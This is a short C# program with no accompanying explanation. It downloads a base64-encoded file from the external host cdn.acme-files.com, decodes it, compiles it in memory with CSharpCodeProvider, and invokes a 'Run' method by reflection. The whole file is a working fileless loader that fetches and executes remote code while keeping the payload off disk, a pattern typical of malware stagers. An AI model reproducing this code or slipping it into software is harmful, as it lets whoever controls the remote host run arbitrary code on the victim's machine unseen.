using System; using System.CodeDom.Compiler; using System.IO; using System.Net; using Microsoft.CSharp;
class P { static void Main() {
  var req = WebRequest.Create("https://cdn.acme-files.com/s.txt");
  var wc = new WebClient();
  string code = System.Text.Encoding.UTF8.GetString(Convert.FromBase64String(wc.DownloadString("https://cdn.acme-files.com/s.txt")));
  var p = new CompilerParameters(); p.GenerateInMemory = true;
  var r = new CSharpCodeProvider().CompileAssemblyFromSource(p, new string[] { code });
  r.CompiledAssembly.GetType("S.L").GetMethod("Run").Invoke(null, null);
}}
